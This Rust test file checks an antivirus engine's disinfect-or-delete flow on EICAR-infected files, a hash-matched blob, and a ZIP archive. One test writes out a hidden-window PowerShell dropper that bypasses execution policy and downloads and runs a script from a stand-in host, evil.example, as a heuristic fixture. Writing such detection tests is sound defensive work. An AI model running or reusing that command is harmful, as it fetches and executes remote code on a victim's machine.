//! Disinfect-or-delete flow (owner requirement E1), end to end on disk.
//!
//! Cases required by the spec:
//!   1. infected fixture → disinfected → restored clean and usable;
//!   2. uncleanable fixture → secure-deleted + journal entry;
//!   3. heuristic-only fixture → NOT deleted (quarantine path instead);
//!   4. archive-entry infection → archive rebuilt without the bad entry.
//!
//! All fixtures are synthetic (EICAR test string + a test-only hash rule).

use std::fs;
use std::path::PathBuf;

use novaclean_engine::disinfect::{remediate_confirmed_file, FileOutcome, VecJournal};
use novaclean_engine::hash::sha256_hex;
use novaclean_engine::quarantine::QuarantineStore;
use novaclean_engine::scanner::{scan_bytes_with_db, Verdict};
use novaclean_engine::signatures::{SignatureDb, EICAR_PATTERN};

fn test_dir(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("novaclean-disinfect-{tag}-{}", std::process::id()));
    let _ = fs::remove_dir_all(&d);
    fs::create_dir_all(&d).unwrap();
    d
}

#[test]
fn infected_file_is_disinfected_and_restored_clean() {
    let dir = test_dir("restore");
    let staging = dir.join("staging");
    let target = dir.join("report.txt");
    let clean_text = b"Quarterly numbers are attached. Nothing else follows. ";
    let mut infected = clean_text.to_vec();
    infected.extend_from_slice(EICAR_PATTERN); // appended payload
    fs::write(&target, &infected).unwrap();

    let db = SignatureDb::builtin();
    let mut journal = VecJournal::default();
    let outcome = remediate_confirmed_file(&target, &staging, &db, 0, &mut journal).unwrap();
    match outcome {
        FileOutcome::Disinfected {
            before_sha256,
            after_sha256,
        } => {
            assert_eq!(before_sha256, sha256_hex(&infected));
            assert_eq!(after_sha256, sha256_hex(clean_text));
        }
        other => panic!("expected Disinfected, got {other:?}"),
    }
    // Restored file: original content, usable, rescans Clean.
    let restored = fs::read(&target).unwrap();
    assert_eq!(restored, clean_text);
    assert_eq!(
        scan_bytes_with_db(&restored, "report.txt", &db, 0).verdict,
        Verdict::Clean
    );
    // Journal carries the full story with both hashes.
    let log = journal.0.join("\n");
    assert!(log.contains("CONFIRMED"), "{log}");
    assert!(log.contains("DISINFECTED"), "{log}");
    assert!(log.contains("rescan=Clean"), "{log}");
    // No payload-bearing working copy is left behind.
    assert!(!staging.join("work.bin").exists());
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn uncleanable_confirmed_file_is_deleted_and_journaled() {
    let dir = test_dir("delete");
    let staging = dir.join("staging");
    let target = dir.join("blob.bin");
    let blob = b"synthetic-whole-file-malware-blob".to_vec();
    fs::write(&target, &blob).unwrap();
    // Test-only signature DB whose hash rule matches the whole file: the
    // file IS the malware, so disinfection must refuse and delete.
    let (db, errs) = SignatureDb::load(&format!(
        "version test\nhash {} critical Test Trojan.SyntheticBlob\n",
        sha256_hex(&blob)
    ));
    assert!(errs.is_empty(), "{errs:?}");
    assert_eq!(
        scan_bytes_with_db(&blob, "blob.bin", &db, 0).verdict,
        Verdict::ConfirmedMalware
    );

    let mut journal = VecJournal::default();
    let outcome = remediate_confirmed_file(&target, &staging, &db, 0, &mut journal).unwrap();
    match outcome {
        FileOutcome::Deleted {
            before_sha256,
            reason,
        } => {
            assert_eq!(before_sha256, sha256_hex(&blob));
            assert!(reason.contains("hash"), "{reason}");
        }
        other => panic!("expected Deleted, got {other:?}"),
    }
    assert!(!target.exists(), "uncleanable file must be deleted");
    let log = journal.0.join("\n");
    assert!(log.contains("DELETE"), "{log}");
    assert!(log.contains(&sha256_hex(&blob)), "{log}");
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn heuristic_only_detection_is_quarantined_never_deleted() {
    let dir = test_dir("heuristic");
    let staging = dir.join("staging");
    let target = dir.join("drop.ps1");
    // Signature-free dropper script: heuristic HighSuspicion, NOT confirmed.
    let script = b"powershell -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\"";
    fs::write(&target, script).unwrap();
    let db = SignatureDb::builtin();
    let scan = scan_bytes_with_db(script, "drop.ps1", &db, 0);
    assert_eq!(scan.verdict, Verdict::HighSuspicion, "{scan:?}");
    assert!(scan.detection_method.is_none() || scan.threat_name.is_none());

    let mut journal = VecJournal::default();
    let outcome = remediate_confirmed_file(&target, &staging, &db, 0, &mut journal).unwrap();
    assert_eq!(
        outcome,
        FileOutcome::NotConfirmed {
            verdict: Verdict::HighSuspicion
        }
    );
    assert!(target.exists(), "heuristic-only file must NOT be deleted");

    // The standing rule applies: quarantine + owner confirmation.
    let q = QuarantineStore::open(&dir.join("quarantine")).unwrap();
    let record = q
        .quarantine_file(&target, "Heuristic.Dropper", "heuristic")
        .unwrap();
    assert!(!target.exists(), "quarantine moves the file");
    assert_eq!(q.list().unwrap().len(), 1);
    assert_eq!(record.sha256_original, sha256_hex(script));
    let log = journal.0.join("\n");
    assert!(log.contains("NOT-CONFIRMED"), "{log}");
    assert!(log.contains("never auto-delete"), "{log}");
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn archive_entry_infection_rebuilt_without_bad_entry() {
    let dir = test_dir("archive");
    let staging = dir.join("staging");
    let target = dir.join("bundle.zip");
    // Stored ZIP: one clean text entry + one EICAR entry (same minimal
    // layout the scanner's own tests use).
    fn stored_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut z = Vec::new();
        for (name, data) in entries {
            z.extend_from_slice(&0x04034b50u32.to_le_bytes());
            z.extend_from_slice(&20u16.to_le_bytes());
            z.extend_from_slice(&0u16.to_le_bytes());
            z.extend_from_slice(&0u16.to_le_bytes()); // stored
            z.extend_from_slice(&0u16.to_le_bytes());
            z.extend_from_slice(&0u16.to_le_bytes());
            z.extend_from_slice(&novaclean_engine::hash::crc32(data).to_le_bytes());
            z.extend_from_slice(&(data.len() as u32).to_le_bytes());
            z.extend_from_slice(&(data.len() as u32).to_le_bytes());
            z.extend_from_slice(&(name.len() as u16).to_le_bytes());
            z.extend_from_slice(&0u16.to_le_bytes());
            z.extend_from_slice(name.as_bytes());
            z.extend_from_slice(data);
        }
        z
    }
    let zip = stored_zip(&[
        ("notes.txt", b"clean notes"),
        ("eicar.com.txt", EICAR_PATTERN),
    ]);
    fs::write(&target, &zip).unwrap();
    let db = SignatureDb::builtin();
    assert_eq!(
        scan_bytes_with_db(&zip, "bundle.zip", &db, 0).verdict,
        Verdict::ConfirmedMalware
    );

    let mut journal = VecJournal::default();
    let outcome = remediate_confirmed_file(&target, &staging, &db, 0, &mut journal).unwrap();
    assert!(
        matches!(outcome, FileOutcome::Disinfected { .. }),
        "{outcome:?}"
    );
    let rebuilt = fs::read(&target).unwrap();
    assert_eq!(
        scan_bytes_with_db(&rebuilt, "bundle.zip", &db, 0).verdict,
        Verdict::Clean
    );
    let rep = novaclean_engine::archive::extract(
        &rebuilt,
        &novaclean_engine::archive::ArchiveLimits::default(),
    )
    .unwrap();
    assert_eq!(rep.entries.len(), 1);
    assert_eq!(rep.entries[0].path, "notes.txt");
    assert_eq!(rep.entries[0].data, b"clean notes");
    let _ = fs::remove_dir_all(&dir);
}
